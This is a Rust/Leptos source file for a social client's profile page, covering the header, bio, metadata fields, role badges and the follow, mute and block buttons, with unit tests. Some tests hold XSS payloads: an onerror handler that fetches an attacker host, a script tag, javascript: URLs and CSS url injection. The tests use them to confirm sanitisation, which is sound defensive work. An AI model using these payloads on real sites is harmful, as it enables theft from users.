//! A profile: who the account is, what can be done about it, and what they posted.
//!
//! The two paints disagreed about this screen in three ways, and this component settles each
//! one: the header's fields (the server said `followers · following`, the client
//! `following · followers`), the bio (the server drew sanitised HTML, the client the text of
//! it), and the verbs (the server drew none). The first two are one tree now; the third is a
//! callback that is absent on the server, so the button keeps its box and loses only its
//! press.
//!
//! What stays with the screen is what this crate may not know: the tab strip, the cards
//! (a client card has verbs, a media viewer and a clock), the pagination control, and the
//! transport behind each verb. They arrive as slots, and the page owns their order — header,
//! tabs, the status list, then whatever the screen adds under it.

use crate::pages::settings::form::{ProfileField, is_link, is_local_account};
use crate::pages::settings::migration::MovedTarget;
use leptos::prelude::*;
use nodus_client_core::model::{Account, CustomEmoji, Relationship, Status};
use nodus_ui::session_style::PublishedStyle;

use crate::components::CardRenderer;
use crate::status_card::StatusCard;
use crate::{display_handle, display_name};

/// How a profile reads the banners an account published for other readers.
///
/// A callback rather than a value because only the browser has a transport: this crate owns
/// the gate and the page's lifecycle, the client owns the request. Absent on the server,
/// which has nothing to ask with and therefore draws no banners.
#[derive(Clone, Copy, Debug)]
pub struct ProfileBanners {
    /// Asks for one account's published style and hands back `None` when it has none.
    pub load: Callback<(String, Callback<Option<PublishedStyle>>)>,
}

/// A profile header with Follow, Mute and Block, then the account's posts.
///
/// `show_statuses` hides the list without forgetting that it is empty: an account with no
/// posts and a screen showing another tab are different states, and only the screen knows
/// which one it is in.
#[component]
#[expect(
    clippy::needless_pass_by_value,
    reason = "a Leptos component receives its props by value"
)]
#[expect(
    clippy::too_many_lines,
    reason = "one profile page: the header, the tabs and the status list are one tree"
)]
pub fn ProfilePage(
    /// The account this page is about.
    account: Account,
    /// How the reader stands with the account, or `None` while nobody has answered: a verb
    /// without an answer would have to guess "follow" or "unfollow".
    relationship: Option<Relationship>,
    /// The posts, as a signal so the client can append a page without rebuilding the header.
    statuses: Signal<Vec<Status>>,
    /// Whether the status list is the tab on show.
    show_statuses: bool,
    /// The screen's own tab strip, drawn between the header and the list.
    #[prop(optional)]
    tabs: Option<ChildrenFn>,
    /// The screen's own foot: the next page, another tab's list, a transport error.
    #[prop(optional)]
    after: Option<ChildrenFn>,
    /// Paints one status. Absent (the server) means the shared card without verbs.
    #[prop(optional)]
    card: Option<CardRenderer>,
    /// How old a status is, in words, from the caller's clock. Only the default card reads
    /// it; a caller that paints its own cards already owns a clock.
    #[prop(optional)]
    age_of: Option<Callback<String, String>>,
    /// Follows or unfollows; the flag says which. Absent on the server.
    #[prop(optional)]
    on_follow: Option<Callback<(String, bool)>>,
    /// Mutes or unmutes; the flag says which. Absent on the server.
    #[prop(optional)]
    on_mute: Option<Callback<(String, bool)>>,
    /// Blocks or unblocks; the flag says which. Absent on the server.
    #[prop(optional)]
    on_block: Option<Callback<(String, bool)>>,
    /// Opens the picture full size. Absent on the server, where the box is inert.
    #[prop(optional)]
    on_avatar: Option<Callback<String>>,
    /// Whether the reader can act on the relationship at all.
    #[prop(default = true)]
    show_verbs: bool,
    /// The metadata rows this account carries, or `None` when the caller has none to show.
    ///
    /// The rows the account published on its profile, ticked where the instance verified
    /// the link. Every profile may carry them, owner or visitor; `owner` below is only the
    /// door into Settings.
    #[prop(optional)]
    fields: Option<Signal<Vec<ProfileField>>>,
    /// Whether the reader owns this profile. The owner gets one door into Settings, where
    /// the account pictures are edited; nobody edits on the page.
    #[prop(default = false)]
    owner: bool,
    /// How this paint reads the banners the account published for readers. Absent on the
    /// server, which has no transport and draws no banners.
    banners: Option<ProfileBanners>,
) -> impl IntoView {
    let published = RwSignal::new(None::<PublishedStyle>);
    let capability = nodus_ui::capabilities::serves();
    if let Some(banners) = banners {
        let account_id = account.id.clone();
        // One read per account, even if the capability answer arrives in two steps: the
        // second run sees the id already asked for and leaves the answer alone.
        let requested = StoredValue::new(None::<String>);
        // Owned by the page, not by the effect run that starts the read. The capability
        // answer re-runs the effect, and a callback created inside it would be disposed
        // with that run before the read answers; `Callback::run` then panics and the
        // banners never reach `published`.
        let done = Callback::new(move |style: Option<PublishedStyle>| published.set(style));
        Effect::new(move |_| {
            let at = capability.get();
            if !nodus_ui::capabilities::reads_public_banners(at.as_ref(), true) {
                requested.set_value(None);
                return;
            }
            if requested.get_value().as_deref() == Some(account_id.as_str()) {
                return;
            }
            requested.set_value(Some(account_id.clone()));
            // The previous account's banners must not stand in for this account's while
            // its own read is in flight.
            published.set(None);
            banners.load.run((account_id.clone(), done));
        });
    }
    let name = display_name(&account.display_name, &account.acct);
    let name_emojis = account.emojis.clone();
    let handle = display_handle(&account.acct);
    let local_account = is_local_account(&account.acct);
    let badge_roles: Vec<nodus_client_core::model::AccountRole> = account
        .roles
        .iter()
        .filter(|role| role.badge)
        .cloned()
        .collect();
    let descriptive_roles: Vec<nodus_client_core::model::AccountRole> = account
        .roles
        .iter()
        .filter(|role| !role.badge)
        .cloned()
        .collect();
    let has_badges = badge_roles.iter().any(|role| !role.name.trim().is_empty());
    let has_descriptive_roles = descriptive_roles
        .iter()
        .any(|role| !role.name.trim().is_empty());
    let badge_chips = has_badges.then(|| {
        view! {
            <div
                class="mt-1 flex flex-wrap items-center gap-1"
                role="group"
                aria-label=if local_account { "Profile tags" } else { "Profile badges" }
                data-profile-badges=""
                data-local-account=local_account.to_string()
            >
                {nodus_ui::components::account_roles::RoleChips(
                    nodus_ui::components::account_roles::RoleChipsProps {
                        roles: badge_roles,
                        badges_only: true,
                        limit: usize::MAX,
                        chip_class: "badge badge-outline badge-sm gap-1",
                    },
                )}
            </div>
        }
    });
    let descriptive_chips = has_descriptive_roles.then(|| {
        view! {
            <div class="mt-2 flex flex-wrap items-center gap-1" data-profile-roles="">
                <span class="text-xs opacity-60">"Roles"</span>
                {nodus_ui::components::account_roles::RoleChips(
                    nodus_ui::components::account_roles::RoleChipsProps {
                        roles: descriptive_roles,
                        badges_only: false,
                        limit: usize::MAX,
                        chip_class: "badge badge-outline badge-sm gap-1",
                    },
                )}
            </div>
        }
    });
    // A move is a redirect the reader can choose to follow: the old profile stays, and this
    // notice is the only place the target is named.
    let moved = account.moved_to.as_ref().map(MovedTarget::of);
    let counts = format!(
        "{} posts · {} following · {} followers",
        account.statuses_count, account.following_count, account.followers_count,
    );
    // The bio is HTML from the instance, sanitised here before `inner_html`: drawing it as
    // text would show a reader the tags instead of the links, and `inner_html` is safe once
    // filtered through the shared allowlist. The account's custom emoji expand in the bio's
    // text nodes. An empty note draws no paragraph rather than an empty one.
    let links = nodus_ui::links::hosts();
    let bio = nodus_ui::html::prepared_with_hosts(&account.note, &account.emojis, &links);
    let field_emojis = account.emojis.clone();
    let has_bio = !bio.is_empty();
    let header = nodus_ui::picture::banner(&account.header);
    let header_still = nodus_ui::picture::banner_still(&account.header);
    let header_shape = nodus_ui::picture::banner_box(account.header_shape());
    // With a published shape the ratio owns the height; without one the layout keeps its
    // shallow strip, exactly as it painted before shapes were read.
    let header_class = if header_shape.is_some() {
        "w-full object-cover"
    } else {
        "h-32 w-full object-cover"
    };
    let has_header = !header.is_empty();
    let avatar = nodus_ui::picture::avatar(&account.avatar);
    let avatar_shape = nodus_ui::picture::avatar_box(account.avatar_shape());
    let has_avatar = !avatar.is_empty();
    let picture = StoredValue::new(avatar.clone());
    // The id is read by three handlers, so it lives in a stored value: a `String` captured
    // by value would make the first handler `FnOnce`, and a stored value is `Copy`.
    let target = StoredValue::new(account.id.clone());
    // An unanswered relationship promises no verb, so every label says nothing ("…") and
    // every button is disabled. A guessed "Follow" is a claim about state nobody has.
    let ready = relationship.is_some();
    let ((follow, follow_on), (mute, mute_on), (block, block_on)) = match relationship {
        Some(found) => (
            if found.following {
                ("Unfollow", false)
            } else {
                ("Follow", true)
            },
            if found.muting {
                ("Unmute", false)
            } else {
                ("Mute", true)
            },
            if found.blocking {
                ("Unblock", false)
            } else {
                ("Block", true)
            },
        ),
        None => (("…", false), ("…", false), ("…", false)),
    };
    // Stored for the same reason the card stores its slots: the children are taken out of
    // the page once, and a captured `ChildrenFn` would have to be cloned out of `Fn`.
    let tabs = StoredValue::new(tabs);
    let after = StoredValue::new(after);

    let rows = move || statuses.get();
    let custom = card;
    let render = move |status: Status| match custom.as_ref() {
        Some(card) => card(status, nodus_ui::media_grid::GalleryMode::Compact),
        None => default_card(status, age_of),
    };
    let list = show_statuses.then(|| {
        view! {
            <ul class="flex flex-col gap-3">
                <For each=rows key=|status| status.id.clone() let:status>
                    {render(status)}
                </For>
            </ul>
        }
    });

    view! {
        <crate::Screen>
            <nodus_ui::PublishedTopBanner style=Signal::derive(move || published.get()) />
            <header class="card overflow-hidden border border-base-300 bg-base-100 shadow-sm">
                {has_header.then(|| view! {
                    // The banner fills the header's width. Its published shape supplies
                    // the height through `aspect-ratio`; an unpublished shape leaves the
                    // layout's fixed strip in place.
                    <nodus_ui::picture::Picture
                        src=header
                        still=header_still
                        shape=header_shape
                        class=header_class
                        priority=true
                    />
                })}
                <div class="card-body gap-3 p-4">
                    <div class="flex items-start gap-3">
                        {face(has_avatar, avatar, avatar_shape, picture, on_avatar, !has_header)}
                        <div class="min-w-0 flex-1">
                            <h1 class="truncate text-lg font-semibold">
                                <crate::EmojiText text=name emojis=name_emojis/>
                            </h1>
                            {badge_chips}
                            <p class="truncate text-sm opacity-60">{handle}</p>
                            {moved
                                .map(|target| {
                                    let MovedTarget { label, href } = target;
                                    view! {
                                        <div
                                            class="mt-2 rounded-box border border-warning/40 bg-warning/10 p-3 text-sm"
                                            data-profile-moved=""
                                        >
                                            <p>
                                                "This account has moved to "
                                                {match href {
                                                    Some(href) => {
                                                        view! { <a class="link" href=href>{label}</a> }
                                                            .into_any()
                                                    }
                                                    None => view! { <span>{label}</span> }.into_any(),
                                                }}
                                                "."
                                            </p>
                                            <p class="mt-1 text-xs opacity-70">
                                                "Follow the new account to keep seeing its posts; this profile is a redirect."
                                            </p>
                                        </div>
                                    }
                                })}
                            <p class="mt-2 text-xs opacity-60">{counts}</p>
                        </div>
                    </div>
                    {owner.then(owner_door)}
                    {has_bio
                        .then(|| {
                            view! {
                                <nodus_ui::components::status::body::translate::TranslatableBio
                                    raw=account.note.clone()
                                    emojis=account.emojis.clone()
                                />
                            }
                        })}
                    {descriptive_chips}
                    {fields.map(|fields| metadata(fields, field_emojis))}
                    <Show when=move || show_verbs>
                        <div class="flex flex-wrap items-center gap-2">
                            {verb(
                                follow,
                                if follow_on { "btn btn-primary btn-sm" } else { "btn btn-outline btn-sm" },
                                follow_on,
                                target,
                                on_follow,
                                ready,
                            )}
                            {verb(mute, "btn btn-ghost btn-sm", mute_on, target, on_mute, ready)}
                            {verb(block, "btn btn-ghost btn-sm text-error", block_on, target, on_block, ready)}
                        </div>
                    </Show>
                </div>
            </header>

            {tabs.with_value(|tabs| tabs.as_ref().map(|tabs| tabs()))}
            {list}
            {after.with_value(|after| after.as_ref().map(|after| after()))}
        </crate::Screen>
    }
}

/// The owner's one door out of the page: Settings, where the account pictures are edited.
///
/// The controls used to live here, in one row that mixed the account's own pictures with
/// the artwork published for readers. Editing a profile on the profile is how those two
/// configurations came to look like one; this link is what is left of it on the page.
///
/// One link, to the settings section that owns the account pictures. A second link straight
/// into the style editor would be a second route into customization, and `docs/04-ui.md`
/// allows the profile at most one.
fn owner_door() -> AnyView {
    view! {
        <p class="text-xs opacity-70" data-profile-owner-door="">
            "Your "
            <a class="link" href="/settings/profile">"profile pictures"</a>
            " are edited in Settings."
        </p>
    }
    .into_any()
}

/// The profile picture, in the rounded box the account row draws.
///
/// The box is drawn even with no picture, so the names beside it keep their place. Without
/// a callback the box is a `span` with the client's title and none of its affordance: the
/// server paints the same rectangle the client boots in, and a picture that is not there
/// would move the name by twelve units.
fn face(
    has_avatar: bool,
    avatar: String,
    shape: Option<nodus_ui::picture::PictureBox>,
    source: StoredValue<String>,
    on_avatar: Option<Callback<String>>,
    priority: bool,
) -> AnyView {
    let still = nodus_ui::picture::avatar_still(&avatar);
    let picture = has_avatar.then(|| {
        view! {
            <nodus_ui::picture::Picture
                src=avatar
                still=still
                width=64
                height=64
                shape=shape
                class="h-16 w-16 rounded-full object-cover"
                priority=priority
            />
        }
    });
    if let Some(on_avatar) = on_avatar {
        return view! {
            <button
                class="avatar cursor-zoom-in"
                type="button"
                title="Expand picture"
                on:click=move |_| on_avatar.run(source.get_value())
            >
                <div class="w-16 rounded-full bg-base-300">{picture}</div>
            </button>
        }
        .into_any();
    }
    view! {
        <span class="avatar cursor-default pointer-events-none" title="Expand picture">
            <div class="w-16 rounded-full bg-base-300">{picture}</div>
        </span>
    }
    .into_any()
}

/// The metadata rows, under the bio: a label and what it points at.
///
/// The block is absent when there are no rows, and each value is a `rel="me"` link only
/// when it is one: the mark says the instance verified a link, so a tick beside a sentence
/// would be a claim about something the instance never checked.
fn metadata(fields: Signal<Vec<ProfileField>>, emojis: Vec<CustomEmoji>) -> AnyView {
    let emojis = StoredValue::new(emojis);
    view! {
        <Show when=move || !fields.get().is_empty()>
            <dl class="mt-2 flex flex-col gap-1 text-sm">
                {move || {
                    fields
                        .get()
                        .into_iter()
                        .map(|field| {
                            emojis.with_value(|emojis| metadata_row(field, emojis))
                        })
                        .collect_view()
                }}
            </dl>
        </Show>
    }
    .into_any()
}

/// One metadata row: the label, then the value and the instance's verdict on it.
///
/// Both halves are plain text from the account, so they go through [`crate::EmojiText`]:
/// known shortcodes expand to the account's own emoji image, unknown shortcodes stay text,
/// and markup in either half is escaped rather than becoming element structure. A linked
/// value keeps the safe anchor and puts the expanded text inside it.
fn metadata_row(field: ProfileField, emojis: &[CustomEmoji]) -> AnyView {
    let value = field.value.trim().to_owned();
    let linked = is_link(&value);
    let name = field.name;
    let value_emojis = emojis.to_vec();
    let name_emojis = emojis.to_vec();
    let shown = if linked {
        view! {
            <a class="link" rel="me" href=value.clone()>
                <crate::EmojiText text=value.clone() emojis=value_emojis/>
            </a>
        }
        .into_any()
    } else {
        view! { <crate::EmojiText text=value.clone() emojis=value_emojis/> }.into_any()
    };
    let mark = field.verified_at.is_some().then(|| {
        view! {
            <span class="badge badge-success badge-xs ml-1" role="img" aria-label="Verified link">
                "✔"
            </span>
        }
    });
    view! {
        <div class="flex gap-2">
            <dt class="shrink-0 font-semibold">
                <crate::EmojiText text=name emojis=name_emojis/>
            </dt>
            <dd class="min-w-0 break-all">{shown}{mark}</dd>
        </div>
    }
    .into_any()
}

/// One relationship verb, in the client's box.
///
/// The button is disabled rather than absent where there is no callback or no relationship:
/// the server paints the whole row the client does, and a control that is missing is a row
/// whose width changes when the client boots.
fn verb(
    label: &'static str,
    class: &'static str,
    on: bool,
    target: StoredValue<String>,
    send: Option<Callback<(String, bool)>>,
    ready: bool,
) -> AnyView {
    let disabled = !ready || send.is_none();
    view! {
        <button
            type="button"
            class=class
            disabled=disabled
            on:click=move |_| {
                if let Some(send) = send {
                    send.run((target.get_value(), on));
                }
            }
        >
            {label}
        </button>
    }
    .into_any()
}

/// The card the server paints and the client's fallback: the shared card with no verbs.
///
/// A boost's age belongs to the boosted post, which is the line the card draws.
fn default_card(status: Status, age_of: Option<Callback<String, String>>) -> AnyView {
    let created_at = status
        .reblog
        .as_ref()
        .map_or(status.created_at.as_str(), |inner| {
            inner.created_at.as_str()
        })
        .to_owned();
    let age = age_of.map_or_else(String::new, |age_of| age_of.run(created_at));
    let inner = status.reblog.as_deref().unwrap_or(&status);
    let author_path = nodus_ui::links::account_path(&inner.account.acct);
    let thread_path =
        nodus_ui::links::status_path(&inner.account.acct, &inner.id, inner.url.as_deref());
    view! {
        <StatusCard
            status=status
            age=age
            author_path=author_path
            thread_path=thread_path
            interactive=false
        />
    }
    .into_any()
}

#[cfg(test)]
mod tests {
    use leptos::prelude::{Owner, RenderHtml as _, Signal};
    use nodus_client_core::model::{Account, AccountRole, MovedAccount};

    use super::{ProfilePage, ProfilePageProps};

    fn render_profile(account: Account) -> String {
        Owner::new().with(|| {
            let statuses = Signal::derive(Vec::new);
            ProfilePage(ProfilePageProps {
                account,
                relationship: None,
                statuses,
                show_statuses: true,
                tabs: None,
                after: None,
                card: None,
                age_of: None,
                on_follow: None,
                on_mute: None,
                on_block: None,
                on_avatar: None,
                show_verbs: false,
                fields: None,
                owner: false,
                banners: None,
            })
            .to_html()
        })
    }

    fn render_owned_profile() -> String {
        Owner::new().with(|| {
            let statuses = Signal::derive(Vec::new);
            ProfilePage(ProfilePageProps {
                account: account_with_picture(),
                relationship: None,
                statuses,
                show_statuses: false,
                tabs: None,
                after: None,
                card: None,
                age_of: None,
                on_follow: None,
                on_mute: None,
                on_block: None,
                on_avatar: None,
                show_verbs: false,
                fields: None,
                owner: true,
                banners: None,
            })
            .to_html()
        })
    }

    fn account_with_picture() -> Account {
        Account {
            id: "1".to_owned(),
            acct: "alice@example.org".to_owned(),
            display_name: "Alice".to_owned(),
            note: String::new(),
            avatar: "https://social.test/media/1/avatar".to_owned(),
            avatar_meta: None,
            header: "https://social.test/media/2/header".to_owned(),
            header_meta: None,
            bot: false,
            locked: false,
            followers_count: 0,
            following_count: 0,
            statuses_count: 0,
            last_status_at: None,
            discoverable: None,
            indexable: None,
            noindex: None,
            fields: Vec::new(),
            also_known_as: Vec::new(),
            moved_to: None,
            emojis: Vec::new(),
            roles: Vec::new(),
        }
    }

    #[test]
    fn a_moved_profile_names_the_target_and_links_to_it() {
        let mut account = account_with_picture();
        account.moved_to = Some(MovedAccount {
            id: "https://example.social/users/heir".to_owned(),
            uri: "https://example.social/users/heir".to_owned(),
            url: "https://example.social/@heir".to_owned(),
            username: "heir".to_owned(),
            acct: "heir@example.social".to_owned(),
            domain: "example.social".to_owned(),
        });
        let html = render_profile(account);
        assert!(html.contains("This account has moved to"), "{html}");
        assert!(html.contains("@heir@example.social"), "{html}");
        assert!(html.contains("href=\"/@heir@example.social\""), "{html}");
        assert!(!html.contains("href=\"/accounts/"), "{html}");
        assert!(html.contains("data-profile-moved"), "{html}");
    }

    fn render_profile_note(note: &str) -> String {
        let account = Account {
            id: "1".to_owned(),
            acct: "alice@example.org".to_owned(),
            display_name: "Alice".to_owned(),
            note: note.to_owned(),
            avatar: String::new(),
            avatar_meta: None,
            header: String::new(),
            header_meta: None,
            bot: false,
            locked: false,
            followers_count: 0,
            following_count: 0,
            statuses_count: 0,
            last_status_at: None,
            discoverable: None,
            indexable: None,
            noindex: None,
            fields: Vec::new(),
            also_known_as: Vec::new(),
            moved_to: None,
            emojis: Vec::new(),
            roles: Vec::new(),
        };
        render_profile(account)
    }

    #[test]
    fn the_profile_pictures_let_the_document_choose_the_still() {
        let mut account = Account {
            id: "1".to_owned(),
            acct: "alice@example.org".to_owned(),
            display_name: "Alice".to_owned(),
            note: String::new(),
            avatar: "https://social.test/media/1/avatar".to_owned(),
            avatar_meta: None,
            header: "https://social.test/media/2/header".to_owned(),
            header_meta: None,
            bot: false,
            locked: false,
            followers_count: 0,
            following_count: 0,
            statuses_count: 0,
            last_status_at: None,
            discoverable: None,
            indexable: None,
            noindex: None,
            fields: Vec::new(),
            also_known_as: Vec::new(),
            moved_to: None,
            emojis: Vec::new(),
            roles: Vec::new(),
        };
        let html = render_profile(account.clone());
        assert_eq!(html.matches("<picture>").count(), 2, "{html}");
        assert!(
            html.contains("srcset=\"https://social.test/media/2/header_static\""),
            "{html}"
        );
        assert!(
            html.contains("srcset=\"https://social.test/media/1/avatar_static\""),
            "{html}"
        );
        assert!(html.contains("width=\"64\""), "{html}");
        // The banner comes first in the document, so it is the one the browser loads eagerly.
        let banner = html.find("header_static").expect("no banner source");
        let avatar = html.find("avatar_static").expect("no avatar source");
        assert!(banner < avatar, "the banner must lead: {html}");
        account.header = String::new();
        let html = render_profile(account);
        assert!(html.contains("loading=\"eager\""), "{html}");
    }

    fn render_profile_with_fields(
        account: Account,
        fields: Vec<crate::pages::settings::form::ProfileField>,
    ) -> String {
        Owner::new().with(|| {
            let statuses = Signal::derive(Vec::new);
            ProfilePage(ProfilePageProps {
                account,
                relationship: None,
                statuses,
                show_statuses: false,
                tabs: None,
                after: None,
                card: None,
                age_of: None,
                on_follow: None,
                on_mute: None,
                on_block: None,
                on_avatar: None,
                show_verbs: false,
                fields: Some(Signal::derive(move || fields.clone())),
                owner: false,
                banners: None,
            })
            .to_html()
        })
    }

    #[test]
    fn profile_fields_draw_account_emojis_and_keep_unknown_shortcodes_as_text() {
        let mut account = account_with_picture();
        account.acct = "ayanepuna@misskey.io".to_owned();
        account.emojis = vec![
            nodus_client_core::model::CustomEmoji {
                shortcode: "pixiv".to_owned(),
                url: "https://cdn.test/pixiv.png".to_owned(),
                static_url: None,
            },
            nodus_client_core::model::CustomEmoji {
                shortcode: "booth_logo".to_owned(),
                url: "https://cdn.test/booth.png".to_owned(),
                static_url: None,
            },
        ];
        let fields = vec![
            crate::pages::settings::form::ProfileField {
                name: ":pixiv:".to_owned(),
                value: "https://pixiv.net/users/1".to_owned(),
                verified_at: None,
            },
            crate::pages::settings::form::ProfileField {
                name: ":booth_logo:".to_owned(),
                value: ":unicode_1d54f_bg_black:".to_owned(),
                verified_at: None,
            },
            crate::pages::settings::form::ProfileField {
                name: "<b>Not markup</b>".to_owned(),
                value: "plain :missing:".to_owned(),
                verified_at: None,
            },
        ];
        let html = render_profile_with_fields(account, fields);
        assert!(
            html.contains("src=\"https://cdn.test/pixiv.png\""),
            "{html}"
        );
        assert!(
            html.contains("src=\"https://cdn.test/booth.png\""),
            "{html}"
        );
        assert!(
            html.contains("href=\"https://pixiv.net/users/1\""),
            "{html}"
        );
        assert!(html.contains(":unicode_1d54f_bg_black:"), "{html}");
        assert!(html.contains(":missing:"), "{html}");
        assert!(!html.contains("<b>Not markup</b>"), "{html}");
        assert!(html.contains("&lt;b&gt;Not markup&lt;/b&gt;"), "{html}");
    }

    #[test]
    fn profile_page_draws_account_emojis_in_the_name_and_the_bio() {
        let mut account = account_with_picture();
        account.display_name = ":blob: <b>Alice</b>".to_owned();
        account.note = "<p>bio :blob:</p>".to_owned();
        account.emojis = vec![nodus_client_core::model::CustomEmoji {
            shortcode: "blob".to_owned(),
            url: "https://cdn.test/blob.png".to_owned(),
            static_url: None,
        }];
        let html = render_profile(account);
        assert_eq!(
            html.matches("src=\"https://cdn.test/blob.png\"").count(),
            2,
            "the name and bio each expand the emoji: {html}"
        );
        assert!(html.contains("&lt;b&gt;Alice&lt;/b&gt;"), "{html}");
        assert!(!html.contains("<b>"), "{html}");
    }

    #[test]
    fn profile_page_sanitizes_account_note_xss() {
        let rendered = render_profile_note(
            "<p>bio</p><img src=x onerror=\"fetch('https://attacker.tld')\"><script>steal()</script>",
        );
        assert!(!rendered.contains("onerror"), "{rendered}");
        assert!(!rendered.contains("attacker.tld"), "{rendered}");
        assert!(!rendered.contains("<script"), "{rendered}");
        assert!(rendered.contains("<p>bio</p>"), "{rendered}");
    }

    #[test]
    fn the_owner_gets_one_door_into_settings_and_no_controls_on_the_page() {
        let html = render_owned_profile();
        assert!(html.contains(r"data-profile-owner-door"), "{html}");
        assert_eq!(
            html.matches(r#"href="/settings/profile""#).count(),
            1,
            "the door is one link, to the settings section that owns the account pictures: {html}"
        );
        assert!(
            !html.contains(r#"href="/settings/styling/editor""#),
            "the profile links to Settings, not over it into the editor: {html}"
        );
        // The four controls are gone; only the door into Settings is left, so a reader who
        // wants to change a picture has exactly one place to go.
        for control in [
            "Change profile picture",
            "Change header image",
            "Add a left side banner",
            "Add a right side banner",
        ] {
            assert!(
                !html.contains(control),
                "{control} still on the page: {html}"
            );
        }
    }

    #[test]
    fn a_strangers_profile_paints_no_door_and_no_controls() {
        let html = render_profile(account_with_picture());
        assert!(!html.contains("data-profile-owner-door"), "{html}");
        for label in [
            "Change profile picture",
            "Change header image",
            "Add a left side banner",
            "Add a right side banner",
        ] {
            assert!(
                !html.contains(label),
                "{label} on a stranger's profile: {html}"
            );
        }
    }
    fn role(
        name: &str,
        badge: bool,
        color: Option<&str>,
        icon_url: Option<&str>,
        description: &str,
    ) -> AccountRole {
        AccountRole {
            name: name.to_owned(),
            color: color.map(str::to_owned),
            icon_url: icon_url.map(str::to_owned),
            description: description.to_owned(),
            badge,
        }
    }

    #[test]
    fn profile_shows_remote_badges_including_age_gates_and_keeps_roles_distinct() {
        let mut account = account_with_picture();
        account.acct = "ada@remote.example".to_owned();
        account.roles = vec![
            role(
                "18+",
                true,
                Some("#ff0000"),
                Some("https://cdn.test/18.png"),
                "Adults only",
            ),
            role("crossed-18", true, None, None, "Crossed 18"),
            role(
                "<b>Bad</b>",
                true,
                Some("#fff; background:url(javascript:alert(1))"),
                Some("javascript:alert(1)"),
                "<script>alert(1)</script>",
            ),
            role("", true, None, None, ""),
            role("Moderator", false, None, None, "Guides the community"),
        ];
        let html = render_profile(account);
        assert!(html.contains("aria-label=\"Profile badges\""), "{html}");
        assert!(html.contains("data-profile-badges"), "{html}");
        assert!(html.contains("18+"), "{html}");
        assert!(html.contains("crossed-18"), "{html}");
        assert!(html.contains("title=\"Adults only\""), "{html}");
        assert!(html.contains("src=\"https://cdn.test/18.png\""), "{html}");
        assert!(html.contains("--role-color: #ff0000"), "{html}");
        assert!(html.contains("data-profile-roles"), "{html}");
        assert!(html.contains("Moderator"), "{html}");
        assert!(html.contains("Guides the community"), "{html}");
        // Plain text is escaped and untrusted colours/icons never reach the document.
        assert!(!html.contains("<script"), "{html}");
        assert!(!html.contains("<b>Bad</b>"), "{html}");
        assert!(html.contains("&lt;b&gt;Bad&lt;/b&gt;"), "{html}");
        assert!(!html.contains("javascript:"), "{html}");
        assert!(!html.contains("background:url"), "{html}");
    }

    #[test]
    fn profile_shows_every_local_tag_as_a_tag_badge() {
        let mut account = account_with_picture();
        account.acct = "ada".to_owned();
        account.roles = vec![
            role("Rust", true, None, None, ""),
            role("Art", true, None, None, ""),
            role("Community", true, None, None, ""),
        ];
        let html = render_profile(account);
        assert!(html.contains("aria-label=\"Profile tags\""), "{html}");
        assert!(html.contains("data-local-account=\"true\""), "{html}");
        for tag in ["Rust", "Art", "Community"] {
            assert!(html.contains(tag), "{tag} missing: {html}");
        }
        assert!(!html.contains("+1"), "the profile caps no tags: {html}");
        assert!(!html.contains("aria-label=\"Profile badges\""), "{html}");
    }

    #[test]
    fn profile_skips_empty_roles_and_draws_no_badge_wrapper_without_them() {
        let mut account = account_with_picture();
        account.roles = vec![role("   ", true, None, None, "")];
        let html = render_profile(account);
        assert!(!html.contains("data-profile-badges"), "{html}");
        assert!(!html.contains("data-role-chip"), "{html}");
    }
}
